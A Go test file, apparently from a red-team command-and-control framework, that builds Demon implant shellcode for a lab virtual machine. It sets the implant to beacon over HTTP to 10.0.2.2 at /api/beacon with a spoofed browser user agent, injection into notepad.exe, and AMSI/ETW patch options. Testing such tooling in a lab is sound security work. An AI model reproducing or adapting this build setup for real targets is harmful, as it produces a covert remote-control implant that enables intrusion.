package builder

import (
	"os"
	"path/filepath"
	"testing"

	"Mugen/pkg/handlers"
	"Mugen/pkg/utils"
)

func findRepoRoot(t *testing.T) string {
	t.Helper()
	root := utils.GetTeamserverPath()
	for i := 0; i < 8; i++ {
		if _, err := os.Stat(filepath.Join(root, "payloads", "Demon")); err == nil {
			return root
		}
		parent := filepath.Dir(root)
		if parent == root {
			break
		}
		root = parent
	}
	t.Fatal("repo root (payloads/Demon) not found")
	return ""
}

// TestDemonShellcodeLabBuild compile Demon shellcode pour la VM lab (MUGEN_LAB_BUILD=1).
func TestDemonShellcodeLabBuild(t *testing.T) {
	if os.Getenv("MUGEN_LAB_BUILD") != "1" {
		t.Skip("set MUGEN_LAB_BUILD=1 to compile lab shellcode")
	}

	root := findRepoRoot(t)
	if err := os.Chdir(root); err != nil {
		t.Fatal(err)
	}

	cc64 := filepath.Join(root, "data/x86_64-w64-mingw32-cross/bin/x86_64-w64-mingw32-gcc")
	cc86 := filepath.Join(root, "data/i686-w64-mingw32-cross/bin/i686-w64-mingw32-gcc")
	if st, err := os.Stat(cc64); err != nil || st.Size() < 1 {
		t.Fatalf("Compiler64 missing: %s", cc64)
	}

	out := os.Getenv("MUGEN_SHELLCODE_OUT")
	if out == "" {
		out = filepath.Join(t.TempDir(), "demon.x64.bin")
	}

	port := os.Getenv("MUGEN_LAB_HTTP_PORT")
	if port == "" {
		port = "18080"
	}

	b := NewBuilder(BuilderConfig{
		Compiler64: cc64,
		Compiler86: cc86,
		Nasm:       "/usr/bin/nasm",
	})
	b.SendConsoleMessage = func(_, _ string) {}
	b.SetSilent(true)
	b.SetArch(ARCHITECTURE_X64)
	b.SetFormat(FILETYPE_WINDOWS_RAW_BINARY)
	b.SetExtension(".x64.bin")
	b.SetOutputPath(out)

	httpCfg := &handlers.HTTP{
		Config: handlers.HTTPConfig{
			Name:         "lab-http",
			Hosts:        []string{"10.0.2.2"},
			HostBind:     "0.0.0.0",
			PortBind:     port,
			PortConn:     port,
			Methode:      "POST",
			HostRotation: "random",
			Secure:       false,
			UserAgent:    "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/124.0.0.0 Safari/537.36",
			Uris:         []string{"/api/beacon"},
		},
	}
	b.SetListener(handlers.LISTENER_HTTP, httpCfg)

	// Même forme que le dialogue Payload du client (champs requis par PatchConfig).
	const labCfg = `{
		"Sleep": "2",
		"Jitter": "15",
		"Injection": {
			"Alloc": "Win32",
			"Execute": "Win32",
			"Spawn64": "C:\\Windows\\System32\\notepad.exe",
			"Spawn32": "C:\\Windows\\SysWOW64\\notepad.exe"
		},
		"Sleep Technique": "WaitForSingleObjectEx",
		"Sleep Jmp Gadget": "None",
		"Stack Duplication": false,
		"Proxy Loading": "None (LdrLoadDll)",
		"Amsi/Etw Patch": "None",
		"Indirect Syscall": false
	}`
	if err := b.SetConfig(labCfg); err != nil {
		t.Fatal(err)
	}

	ok := b.Build()
	if !ok {
		t.Fatal("Demon shellcode build failed (voir logs compile ci-dessus)")
	}
	payload := b.GetPayloadBytes()
	if len(payload) < 4096 {
		t.Fatalf("payload too small: %d bytes", len(payload))
	}
	if err := os.WriteFile(out, payload, 0o644); err != nil {
		t.Fatal(err)
	}
	t.Logf("wrote %s (%d bytes)", out, len(payload))
	b.DeletePayload()
}